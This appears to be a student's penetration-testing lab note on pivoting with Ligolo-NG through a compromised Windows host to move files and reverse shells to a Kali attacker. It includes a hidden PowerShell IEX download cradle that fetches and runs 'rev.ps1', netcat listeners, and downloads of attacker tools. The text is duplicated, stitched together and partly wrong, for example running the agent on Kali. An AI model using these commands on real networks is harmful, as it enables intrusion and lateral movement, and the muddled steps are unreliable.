## 🛠 Ligolo-NG: Full Pivoting Workflow (File Transfer + Reverse Shells)

This note demonstrates how to pivot through an intermediate Windows machine (**MS01**) to reach **Kali Linux** from another internal machine (**MS02**) using **Ligolo-NG**.

---

### 🧠 Scenario Overview

- `MS01` has a **second IP**: `10.10.123.148`
- `Kali` IP: `192.168.45.203`
- `MS02` **cannot** reach `Kali` directly
- `MS02` **can reach** `MS01`
- **Goal**: Use `MS01` as a pivot to access Kali services (for downloading files or receiving shells)

---

### ✅ Step 1: Start Ligolo Server on Kali

On **Kali**, start the Ligolo server to accept agent connections.

```bash
ligolo-ng agent -connect 192.168.45.203:11601
```

In another terminal, run:

```bash
ligolo-ng proxy -listen 0.0.0.0:11601
```

---

### ✅ Step 2: Run Ligolo Agent on MS01 (Pivot)

Upload the Ligolo agent to `MS01`, then run it to connect to your Kali server:

```powershell
ligolo.exe -connect 192.168.45.203:11601
```

Once connected, in the Ligolo session on Kali:

```bash
session
```

Then select MS01's session:

```bash
use <session_id>
```

---

### ✅ Step 3: Create a Tunnel (TUN Interface)

Inside the selected session:

```bash
start
```

This sets up a virtual interface like `tun0`. You’ll now have access to the internal network via `MS01`.

---

### ✅ Step 4: Serve File from Kali

On Kali, start a Python web server to serve the file:

```bash
python3 -m http.server 80
```

This exposes files via:

```
http://192.168.45.203:80
```

---

### ✅ Step 5: Port Forward from MS01 to Kali

You need to port forward MS01’s external IP:80 to Kali’s IP:80.

In the active Ligolo session:

```bash
listener_add --addr 0.0.0.0:80 --to 192.168.45.203:80 --tcp
```

*Alternative if Kali is tunneled locally via the agent (within MS01 session):*

```bash
listener_add --addr 0.0.0.0:80 --to 127.0.0.1:80 --tcp
```

---

### ✅ Step 6: Download File from MS02 via MS01

Now on `MS02`, run:

```powershell
wget http://10.10.123.148:80/test
```

Or:

```powershell
Invoke-WebRequest -Uri http://10.10.123.148:80/test -OutFile test
```

This will fetch the file from Kali **through MS01**.

---

### 🐚 Optional: Set Up a Reverse Shell via MS01

Suppose you want `MS02` to send a reverse shell back to Kali through `MS01`.

On the MS01 Ligolo session, forward port `443`:

```bash
listener_add --addr 0.0.0.0:443 --to 192.168.45.203:443 --tcp
```

On Kali, start a listener:

```bash
nc -lvnp 443
```

Now on MS02, trigger the reverse shell:

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX(New-Object Net.WebClient).DownloadString('http://10.10.123.148:443/rev.ps1')"
```

---

### 🔄 ### 🌐 Network Scenario

- **Kali IP**: `192.168.45.203` (attacker)
- **MS01**: Internal pivot box, has second IP `10.10.123.148`
- **MS02**: Deeper internal machine, cannot reach Kali directly
- **Goal**: Access internal services and transfer files using Ligolo-NG

---

### 📦 Step 1: Setup Ligolo-NG on Kali

Clone the repository and build the binaries:

```bash
git clone https://github.com/nicocha30/ligolo-ng.git
cd ligolo-ng
make
```

You will now have:

- `proxy` (Kali server-side)
- `agent` (to run on pivot machine like MS01)

---

### 🚀 Step 2: Start Ligolo Proxy on Kali

Run the Ligolo-NG proxy server on Kali:

```bash
./proxy -listen 0.0.0.0:11601
```

---

### 💉 Step 3: Upload & Run Agent on MS01

Copy `agent.exe` to MS01 and run:

```
iwr http://192.168.45.186:80/Tools/ligolo/agent.exe -OutFile agent.exe
```

```powershell
.\agent.exe -connect 192.168.45.186:11601 --ignore-cert
```

This connects back to the Kali listener.

---

### 🔎 Step 4: Manage Sessions from Kali

Once the agent connects, list available sessions:

```bash
session
```

Select the session for MS01:

```bash
use <session_id>
```

---

### 🔁 Step 5: Start Tunnel (TUN Interface)

Inside the session:

```bash
start
```

You’ll now see a new interface on Kali (usually `tun0`).

---

### 🔧 Step 6: Configure Route to Internal Network

To access internal services through the tunnel:

```bash
ip route add 10.10.0.0/16 dev tun0
```

Or if using 240.0.0.1 as gateway:

```bash
ip route add 240.0.0.1 dev tun0
```

You can now access all services reachable by MS01 internally.

---

### 🌐 Step 7: Scan or Access Internal Services

Use internal scanning tools:

```bash
nmap -sT -Pn 240.0.0.1
```

Access RDP:

```bash
xfreerdp /v:240.0.0.1 /u:Administrator /p:YourPassword
```

Or connect to internal services directly:

```bash
nc 240.0.0.1 445       # SMB
nc 240.0.0.1 1433      # MSSQL
```

---

### 🧩 Optional: Add Listener for HTTP or Reverse Shell Pivoting

Forward port from MS01 to Kali:

```bash
listener_add --addr 0.0.0.0:80 --to 192.168.45.224:80 --tcp
```

From MS02, download files using:

```powershell
wget http://10.10.123.148:80/test.exe
```

Or for PowerShell:

```powershell
Invoke-WebRequest -Uri http://10.10.123.148:80/test.exe -OutFile test.exe
```

---```

---

## 📚 References

- [Ligolo-NG Medium Guide](https://arth0s.medium.com/ligolo-ng-pivoting-reverse-shells-and-file-transfers-6bfb54593fa5)
- [Ligolo-NG GitHub Wiki - Localhost Tunneling](https://github.com/nicocha30/ligolo-ng/wiki/Localhost)


Ligolo works easily and does the heavy lift - (sorry for long post, but would be nice so others can see it here, also will pin it)
 
MS01 has 10.10.123.148 as 2nd IP,
Kali IP is 192.168.45.203,
MS02 can't reach KALI , so needs to go through MS01 to reach Kali , right?,

Mindset : Let's say you want to download a file from your KALI like usual where you opened this -> 
python3 -m http.server 80
  !
You have opened server on 192.168.45.203:80   , but MS02 ONLY reaches MS01 , so you need to port forward . 
To make thing simple for myself I added a listener that does this port forwarding MS:80 to KALI:80 , looks like  this on session 1 (where MS01 is connected)-> 
listener_add --addr 0.0.0.0:80 --to 127.0.0.1:80 --tcp

How to reach Kali IP now to download something? On MS02 a command like this -> wget MS01:80 , and will redirect to KALI:80 .. 
In your care (just as an example, don't take it blindly copy paste), 
powershell wget http://10.10.123.148:80/test
 
And that's it .. 

SAME goes for let's say a reverse shell .. add a new listener but with port 443 for example , and so on! 

IF that is not working either, consider you are ADMIN on the first pivot machine , you can play with that machine to do WATHEVER you need.. what do you think , adding a rule to have port 80 and 443 in exceptions could do the trick? Play around , and read about this again, and again. Took me 1 hour to play with this and understand the principle how it works .

Saved my day  -> https://arth0s.medium.com/ligolo-ng-pivoting-reverse-shells-and-file-transfers-6bfb54593fa5


How to Port Forwad all internal ports? ---> you connect to agent on port 11601 server , choose session, and in that session you start tunneling using the virtual network called whatever you chosed. After doing that add route 240.0.0.1 and that's all , every local port is forwarded to your Kali and you will use 240.0.0.1 to access the internal ports of that machine -> https://github.com/nicocha30/ligolo-ng/wiki/Localhost (edited)
Medium
Ligolo-ng — Pivoting, Reverse Shells and File Transfers
Let’s talk about pivoting in the context of ethical hacking. In the simplest of terms, pivoting entails moving deeper into a network that…

GitHub
Localhost
An advanced, yet simple, tunneling/pivoting tool that uses a TUN interface. - nicocha30/ligolo-ng


#### Proxy
```
./proxy -certfile cert.pem -keyfile key.pem 
```

```
start
```
```
sudo ip link delete ligolo
```
```
sudo ip link set ligolo up
```
```
sudo ip route add 192.168.110.0/24 dev ligolo
```
```
 ip route add 240.0.0.1/32 dev ligolo
```


#### Agent
```
iwr http://10.10.14.6:80/Tools/ligolo/agent.exe -OutFile agent.exe
```
```
.\agent.exe -connect 192.168.45.208:11601 --ignore-cert
```
```
.\agent.exe -connect 192.168.49.105:11601 --ignore-cert
```
```
./agent -connect 10.10.14.115:11601 --ignore-cert
```

https://software-sinner.medium.com/how-to-tunnel-and-pivot-networks-using-ligolo-ng-cf828e59e740

### Or you could just autoroute

```
./agent -connect 10.10.14.115:11601 --ignore-cert
```



## Remote Port Forward From Pivot for Shell

```
listener_add --addr 0.0.0.0:7777 --to 10.10.110.100:7777 --tcp
```

```
powershell -Command "(New-Object Net.WebClient).DownloadFile('http://10.10.14.115:80/Scripts/WinTools/nc64.exe', 'nc2.exe')"
```